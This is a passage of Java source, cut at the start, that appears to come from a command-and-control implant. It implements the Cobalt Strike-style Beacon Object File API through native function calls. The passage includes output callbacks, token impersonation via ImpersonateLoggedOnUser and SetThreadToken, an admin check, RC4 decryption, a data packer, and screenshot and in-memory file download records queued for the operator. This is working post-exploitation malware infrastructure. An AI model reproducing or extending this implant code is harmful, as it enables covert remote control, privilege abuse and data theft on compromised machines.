		if (ret == layoutLong) return long.class;
		return Object.class;
	}

	/** Descriptor-driven MethodType: ADDRESS becomes the runtime carrier class. */
	private static java.lang.invoke.MethodType adapterType(Object ret, Object[] layouts) {
		Class<?>[] p = new Class<?>[layouts.length];
		for (int i = 0; i < p.length; i++)
			p[i] = layouts[i] == layoutAddr ? addrCarrier : (layouts[i] == layoutLong ? long.class : int.class);
		Class<?> r = ret == null ? void.class : (ret == layoutAddr ? addrCarrier : int.class);
		return java.lang.invoke.MethodType.methodType(r, p);
	}

	static long addr(Object segment) throws Exception {
		if (segment == null) return 0;
		if (segment instanceof Number) return ((Number) segment).longValue();
		return ((Long) mAddress.invoke(segment)).longValue();
	}

	private static ByteBuffer buf(Object segment, int size) throws Exception {
		Object seg = segment;
		if (seg instanceof Number) seg = mOfAddress.invoke(null, Long.valueOf(((Number) seg).longValue()));
		if (size > 0) seg = mReinterpret.invoke(seg, Long.valueOf(size));
		return ((ByteBuffer) mAsByteBuffer.invoke(seg)).order(ByteOrder.LITTLE_ENDIAN);
	}

	private static void closeArena() {
		if (arena == null) return;
		try { mClose.invoke(arena); } catch (Throwable ignored) {}
		arena = null;
		stubCache = null;
	}

	/** Mirrors BeaconOutput(): a NULL payload emits nothing, like the C agent. */
	private static void record(int type, String text) {
		if (out == null || text == null) return;
		out.put32(taskId);
		out.put32(51);
		out.put32(type);
		out.putBytes(text == null ? new byte[0] : text.getBytes(StandardCharsets.UTF_8));
	}

	// ================= Beacon API upcall targets =================

	static void uo(int type, Object data, int len) {
		if (out == null) return;
		out.put32(taskId);
		out.put32(51);
		out.put32(type);
		out.putBytes(read(data, len));
	}

	static void up(Object type, Object fmt, Object a1, Object a2, Object a3, Object a4) {
		if (out == null) return;
		if (dbgOn) System.out.println("[pic] up type=" + type + " fmt=" + fmt + " a1=" + a1 + " a2=" + a2 + " a3=" + a3 + " a4=" + a4);
		String s = cstr(fmt);
		if (s == null) return;                      // C: if (fmt == NULL) return;
		lastVarargs = new Object[]{a1, a2, a3, a4};
		out.put32(taskId);
		out.put32(51);
		out.put32(val(type));
		// the C packs vsnprintf()'s length + 1, so the payload carries the terminating NUL
		out.putBytes((printf(s, lastVarargs) + "\0").getBytes(StandardCharsets.UTF_8));
	}

	static void dataParse(Object parser, Object buffer, int size) {
		try {
			if (parser == null) return;
			long b = addr(buffer);
			if (b == 0) return;                    // C: if (parser == NULL || buffer == NULL) return;
			ByteBuffer dp = buf(parser, 24);
			dp.putLong(0, b);                      // original
			dp.putLong(8, b + 4);                  // buffer  (the 4-byte total length is skipped)
			dp.putInt(16, size - 4);               // length
			dp.putInt(20, size - 4);               // size
		} catch (Throwable ignored) {}
	}

	static int dataInt(Object datap) {
		return dataTake(datap, 4, 0);
	}

	static int dataShort(Object datap) {
		return dataTake(datap, 2, 1);
	}

	private static int dataTake(Object datap, int width, int kind) {
		try {
			ByteBuffer dp = buf(datap, 24);
			int length = dp.getInt(16);
			if (length < width) return 0;
			long buffer = dp.getLong(8);
			ByteBuffer src = buf(buffer, width);
			int v = kind == 0 ? src.getInt(0) : (short) src.getShort(0);
			dp.putLong(8, buffer + width);
			dp.putInt(16, length - width);
			return v;
		} catch (Throwable t) {
			return 0;
		}
	}

	static int dataLength(Object datap) {
		try { return buf(datap, 24).getInt(16); } catch (Throwable t) { return 0; }
	}

	static Object dataExtract(Object datap, Object sizePtr) {
		try {
			ByteBuffer dp = buf(datap, 24);
			int length = dp.getInt(16);
			if (length < 4) return null;
			long buffer = dp.getLong(8);
			int n = buf(buffer, 4).getInt(0);
			if (n < 0 || n > length - 4) n = Math.max(0, length - 4);
			dp.putLong(8, buffer + 4 + n);
			dp.putInt(16, length - 4 - n);
			if (sizePtr != null) buf(sizePtr, 4).putInt(0, n);
			return mOfAddress.invoke(null, Long.valueOf(buffer + 4));
		} catch (Throwable t) {
			return null;
		}
	}

	static void formatAlloc(Object format, int maxsz) {
		try {
			ByteBuffer f = buf(format, 24);
			Object seg = mAlloc.invoke(arena, (long) Math.max(maxsz, 1));
			long a = addr(seg);
			f.putLong(0, a);
			f.putLong(8, a);
			f.putInt(16, 0);
			f.putInt(20, maxsz);
		} catch (Throwable ignored) {}
	}

	static void formatReset(Object format) {
		try {
			ByteBuffer f = buf(format, 24);
			long original = f.getLong(0);
			int size = f.getInt(20);
			ByteBuffer bb = buf(original, size);
			for (int i = 0; i < size; i++) bb.put(i, (byte) 0);
			f.putLong(8, original);
			f.putInt(16, 0);
		} catch (Throwable ignored) {}
	}

	static void formatAppend(Object format, Object text, int len) {
		try {
			ByteBuffer f = buf(format, 24);
			long buffer = f.getLong(8);
			int length = f.getInt(16), size = f.getInt(20);
			if (text == null || len <= 0 || length + len > size) return;
			byte[] src = read(text, len);
			ByteBuffer bb = buf(buffer, length + len);
			bb.position(length);
			bb.put(src, 0, Math.min(len, src.length));
			f.putLong(8, buffer + len);
			f.putInt(16, length + len);
		} catch (Throwable ignored) {}
	}

	static void formatPrintf(Object format, Object fmtSeg, Object a1, Object a2, Object a3, Object a4) {
		try {
			lastVarargs = new Object[]{a1, a2, a3, a4};
			ByteBuffer f = buf(format, 24);
			int length = f.getInt(16), size = f.getInt(20);
			String fmt = cstr(fmtSeg);
			if (fmt == null) return;
			byte[] s = printf(fmt, lastVarargs).getBytes(StandardCharsets.UTF_8);
			if (s.length == 0 || length + s.length > size) return;
			ByteBuffer bb = buf(f.getLong(8), length + s.length);
			bb.position(length);
			bb.put(s, 0, s.length);
			f.putLong(8, f.getLong(8) + s.length);
			f.putInt(16, length + s.length);
		} catch (Throwable ignored) {}
	}

	static Object formatToString(Object format, Object sizePtr) {
		try {
			ByteBuffer f = buf(format, 24);
			if (sizePtr != null) buf(sizePtr, 4).putInt(0, f.getInt(16));
			return mOfAddress.invoke(null, Long.valueOf(f.getLong(0)));
		} catch (Throwable t) {
			return null;
		}
	}

	static void formatFree(Object format) {
		try {
			ByteBuffer f = buf(format, 24);
			f.putLong(8, 0);
			f.putInt(16, 0);
			f.putInt(20, 0);
		} catch (Throwable ignored) {}
	}

	static void formatInt(Object format, int value) {
		try {
			ByteBuffer f = buf(format, 24);
			int length = f.getInt(16), size = f.getInt(20);
			if (length + 4 > size) return;
			ByteBuffer bb = buf(f.getLong(8), length + 4);
			bb.putInt(length, Integer.reverseBytes(value));
			f.putLong(8, f.getLong(8) + 4);
			f.putInt(16, length + 4);
		} catch (Throwable ignored) {}
	}

	static int useToken(Object token) {
		// C: ImpersonateLoggedOnUser(token) || SetThreadToken(NULL, token)
		try {
			Object r = call("kernel32", "ImpersonateLoggedOnUser", new Object[]{ADDRESS}, JAVA_INT,
					new Object[]{token});
			if (r instanceof Number && ((Number) r).intValue() != 0) return 1;
			r = call("kernel32", "SetThreadToken", new Object[]{ADDRESS, ADDRESS}, JAVA_INT,
					new Object[]{null, token});
			return r instanceof Number && ((Number) r).intValue() != 0 ? 1 : 0;
		} catch (Throwable t) {
			return 0;
		}
	}

	static void revertToken() {}

	static int isAdmin() {
		Boolean b = Agent.isElevatedBoxed();
		return b == null ? 1 : (b.booleanValue() ? 1 : 0);
	}

	static Object toWideChar(Object str) {
		try {
			String s = new String(read(str, bytes(str)), StandardCharsets.UTF_8);
			byte[] b = s.getBytes(StandardCharsets.UTF_16LE);
			byte[] out = new byte[b.length + 2];
			System.arraycopy(b, 0, out, 0, b.length);
			return mOfArray.invoke(null, (Object) out);
		} catch (Throwable t) {
			return null;
		}
	}

	static int addValue(Object keyPtr, Object valuePtr) {
		try {
			String k = new String(read(keyPtr, bytes(keyPtr)), StandardCharsets.UTF_8);
			VALUES.put(k, read(valuePtr, bytes(valuePtr)));
			return 1;
		} catch (Throwable t) {
			return 0;
		}
	}

	static Object getValue(Object keyPtr) {
		try {
			String k = new String(read(keyPtr, bytes(keyPtr)), StandardCharsets.UTF_8);
			byte[] v = VALUES.get(k);
			return v == null || v.length == 0 ? null : nativeCopy(v);
		} catch (Throwable t) {
			return null;
		}
	}

	static int removeValue(Object keyPtr) {
		try {
			String k = new String(read(keyPtr, bytes(keyPtr)), StandardCharsets.UTF_8);
			return VALUES.remove(k) != null ? 1 : 0;
		} catch (Throwable t) {
			return 0;
		}
	}

	/** MemAllocLocal(DWORD): zeroed block from the BOF arena (utils.cpp LocalAlloc). */
	static Object memAllocLocal(int size) {
		try {
			return allocate(Math.max(size, 0));
		} catch (Throwable t) {
			return null;
		}
	}

	/** MemReallocLocal(LPVOID*, DWORD): resize, keeping the leading bytes (utils.cpp LocalReAlloc). */
	static Object memReallocLocal(Object buffer, int size) {
		try {
			long n = Math.max(size, 0);
			if (buffer == null) return allocate(n);
			if (mRealloc != null) return mRealloc.invoke(arena != null ? arena : global(), buffer, n);
			int old = bytes(buffer);
			Object next = allocate(n);
			if (old > 0 && n > 0) buf(next, (int) Math.min(old, n)).put(buf(buffer, (int) Math.min(old, n)));
			return next;
		} catch (Throwable t) {
			return null;
		}
	}

	/** MemFreeLocal(LPVOID*, DWORD): wipe the block, then clear the caller's pointer. */
	static void memFreeLocal(Object ptrPtr, int size) {
		try {
			if (ptrPtr == null) return;
			ByteBuffer pp = buf(ptrPtr, 8);
			long a = pp.getLong(0);
			if (a == 0) return;
			ByteBuffer b = buf(a, size);
			for (int i = 0; i < size; i++) b.put(i, (byte) 0);
			pp.putLong(0, 0L);
		} catch (Throwable ignored) {}
	}

	/** BeaconGetSpawnTo(): the C build leaves the buffer untouched. */
	static void beaconGetSpawnTo(Object buffer, int length) {}

	/** BeaconSpawnTemporaryProcess(): FALSE, like the C build. */
	static int beaconSpawnTemporaryProcess(int x86, int ignoreToken, Object sInfo, Object pInfo) {
		return 0;
	}

	/** BeaconCleanupProcess(): no-op, like the C build. */
	static void beaconCleanupProcess(Object pInfo) {}

	static int beaconRegisterThreadCallback(Object callback, Object data) {
		return 1;
	}

	static int beaconUnregisterThreadCallback() {
		return 1;
	}

	/** BeaconWakeup(): nudge the poll loop so the async records go out on the next beat. */
	static void beaconWakeup() {
		wakeSeq++;
	}

	/** BeaconGetStopJobEvent(): no stop event outside an async context. */
	static Object beaconGetStopJobEvent() {
		return null;
	}

	// ---- beacon internals: config.cpp, Crypt.cpp, Packer.cpp ----

	/** getProfile(): "" like config.cpp. */
	static Object getProfileLocal() {
		try {
			Object seg = allocate(1);
			buf(seg, 1).put(0, (byte) 0);
			return seg;
		} catch (Throwable t) {
			return null;
		}
	}

	/** getProfileSize(): 1, the length of "" -- like config.cpp. */
	static int getProfileSizeLocal() {
		return 1;
	}

	/** DecryptRC4(data, dataLength, key, keyLength): in-place, like Crypt.cpp. */
	static void decryptRc4(Object data, int dataLength, Object key, int keyLength) {
		try {
			if (data == null || dataLength <= 0) return;
			byte[] k = read(key, Math.min(Math.max(keyLength, 0), 16));
			if (k.length == 0) return;
			byte[] v = read(data, dataLength);
			byte[] plain = Crypt.rc4(k, v);
			if (plain == null || plain.length < dataLength) return;
			buf(data, dataLength).put(plain, 0, dataLength);
		} catch (Throwable ignored) {}
	}

	/** memcpy() for objects built without a CRT. */
	static Object memcpyLocal(Object dst, Object src, int count) {
		try {
			if (dst == null || src == null || count <= 0) return dst;
			buf(dst, count).put(read(src, count));
		} catch (Throwable ignored) {}
		return dst;
	}

	/** memset() for objects built without a CRT. */
	static Object memsetLocal(Object dst, int value, int count) {
		try {
			if (dst == null || count <= 0) return dst;
			ByteBuffer bb = buf(dst, count);
			for (int i = 0; i < count; i++) bb.put(i, (byte) value);
		} catch (Throwable ignored) {}
		return dst;
	}

	// Packer layout: DWORD size / DWORD capacity / BYTE* buffer / DWORD index
	private static final int PK_SIZE = 0, PK_CAPACITY = 4, PK_BUFFER = 8, PK_INDEX = 16;

	/** Packer(BYTE* buffer, ULONG size). */
	static void packerCtor(Object self, Object buffer, long size) {
		try {
			ByteBuffer s = buf(self, 24);
			s.putInt(PK_SIZE, (int) Math.max(size, 0));
			s.putInt(PK_CAPACITY, (int) Math.max(size, 0));
			s.putLong(PK_BUFFER, buffer == null ? 0L : addr(buffer));
			s.putInt(PK_INDEX, 0);
		} catch (Throwable ignored) {}
	}

	static void packerDtor(Object self) {}

	/** Packer::operator new(): the arena owns the block until the call ends. */
	static Object packerNew(long size) {
		try {
			return allocate(Math.max(size, 0));
		} catch (Throwable t) {
			return null;
		}
	}

	static void packerDelete(Object p) {}

	/** Packer::data(). */
	static Object packerData(Object self) {
		try {
			return mOfAddress.invoke(null, Long.valueOf(buf(self, 24).getLong(PK_BUFFER)));
		} catch (Throwable t) {
			return null;
		}
	}

	/** Packer::Unpack8(). */
	static int packerUnpack8(Object self) {
		try {
			ByteBuffer s = buf(self, 24);
			int size = s.getInt(PK_SIZE), index = s.getInt(PK_INDEX);
			if (size - index < 1) return 0;
			int value = buf(s.getLong(PK_BUFFER) + index, 1).get(0) & 0xff;
			s.putInt(PK_INDEX, index + 1);
			return value;
		} catch (Throwable t) {
			return 0;
		}
	}

	/** Packer::Unpack32(). */
	static int packerUnpack32(Object self) {
		try {
			ByteBuffer s = buf(self, 24);
			int size = s.getInt(PK_SIZE), index = s.getInt(PK_INDEX);
			if (size - index < 4) return 0;
			int value = buf(s.getLong(PK_BUFFER) + index, 4).getInt(0);
			s.putInt(PK_INDEX, index + 4);
			return value;
		} catch (Throwable t) {
			return 0;
		}
	}

	/** Packer::UnpackBytesCopy(ULONG*): length-prefixed block, copied out. */
	static Object packerUnpackBytesCopy(Object self, Object sizePtr) {
		try {
			ByteBuffer s = buf(self, 24);
			int n = packerUnpack32(self);
			if (sizePtr != null) buf(sizePtr, 4).putInt(0, n);
			int size = s.getInt(PK_SIZE), index = s.getInt(PK_INDEX);
			if (n <= 0 || size - index < n) return null;
			Object copy = allocate(n);
			buf(copy, n).put(buf(s.getLong(PK_BUFFER) + index, n));
			s.putInt(PK_INDEX, index + n);
			return copy;
		} catch (Throwable t) {
			return null;
		}
	}

	static void axScreenshot(Object note, Object data, int len) {
		if (out == null) return;
		out.put32(taskId);
		out.put32(51);
		out.put32(CALLBACK_AX_SCREENSHOT);
		out.putString(new String(read(note, bytes(note)), StandardCharsets.UTF_8));
		out.putBytes(read(data, len));
	}

	static void axDownloadMemory(Object name, Object data, int len) {
		if (out == null) return;
		out.put32(taskId);
		out.put32(51);
		out.put32(CALLBACK_AX_DOWNLOAD_MEM);
		out.putString(new String(read(name, bytes(name)), StandardCharsets.UTF_8));
		out.putBytes(read(data, len));
	}

	// ================= small helpers =================

	private static byte[] read(Object segment, int len) {
		if (segment == null || len <= 0) return new byte[0];
		try {
			ByteBuffer bb = buf(segment, len);
			byte[] dst = new byte[len];
			bb.position(0);
			bb.get(dst, 0, len);
			return dst;
		} catch (Throwable t) {
			return new byte[0];
		}
	}

	/** Copy into native memory: the FFM only accepts native segments as ADDRESS parameters. */
	private static Object nativeCopy(byte[] src) throws Throwable {
		Object seg = mAlloc.invoke(arena, (long) src.length);
		ByteBuffer bb = buf(seg, src.length);
		bb.position(0);
		bb.put(src);
		return seg;
	}

	private static int bytes(Object segment) {
		try {
			Object bs = mByteSize.invoke(segment);
			return bs instanceof Number ? ((Number) bs).intValue() : 0;
		} catch (Throwable t) {
			return 0;
		}
	}

	/** StrLenA() for an upcall ADDRESS parameter; null for a NULL pointer (like the C's guards). */
	private static String cstr(Object segment) {
		if (segment == null) return null;
		try {
			long a = addr(segment);
			if (a == 0) return null;
			int n = bytes(segment);
			if (n <= 0) n = 1024;                    // ADDRESS params arrive as 0-length segments
			byte[] raw = read(a, n);
			int end = 0;
			while (end < raw.length && raw[end] != 0) end++;
			return new String(raw, 0, end, StandardCharsets.UTF_8);
		} catch (Throwable t) {
			return "";
		}
	}

	/** %s argument: an address holds a C string, anything else is printed as a number. */
	private static String strOf(Object v) {
		if (v == null) return null;
		String s = cstr(v);
		if (s != null && s.length() > 0) return s;
		return Long.toString(val(v));
	}

	/** Tiny printf for the %d %u %x %s %c %% subset used by shipped BOFs. */
	private static String printf(String fmt, Object[] args) {
		StringBuilder sb = new StringBuilder();
		int idx = 0;
		for (int i = 0; i < fmt.length(); i++) {
			char c = fmt.charAt(i);
			if (c != '%') { sb.append(c); continue; }
			if (i + 1 >= fmt.length()) break;
			char t = fmt.charAt(++i);
			Object v = idx < args.length ? args[idx++] : null;
			if (t == 'd' || t == 'u') sb.append(num(v));
			else if (t == 'x') sb.append(Long.toString(val(v), 16));
			else if (t == 's') { String s = strOf(v); sb.append(s == null ? "(null)" : s); }
			else if (t == 'c') sb.append((char) val(v));
			else if (t == '%') { sb.append('%'); idx--; }
			else { sb.append('%').append(t); }
		}
		return sb.toString();
	}

	private static long val(Object v) {
		if (v instanceof Number) return ((Number) v).longValue();
		if (v == null) return 0;
		try { return addr(v); } catch (Throwable t) { return 0; }
	}

	private static String num(Object v) {
		return Long.toString(val(v));
	}

	private static int u16(byte[] b, int i) {
		return (b[i] & 0xff) | ((b[i + 1] & 0xff) << 8);
	}

	private static int u32(byte[] b, int i) {
		return (b[i] & 0xff) | ((b[i + 1] & 0xff) << 8) | ((b[i + 2] & 0xff) << 16) | ((b[i + 3] & 0xff) << 24);
	}

	static long le32Of(byte[] b, int i) {
		return u32(b, i) & 0xffffffffL;
	}
}
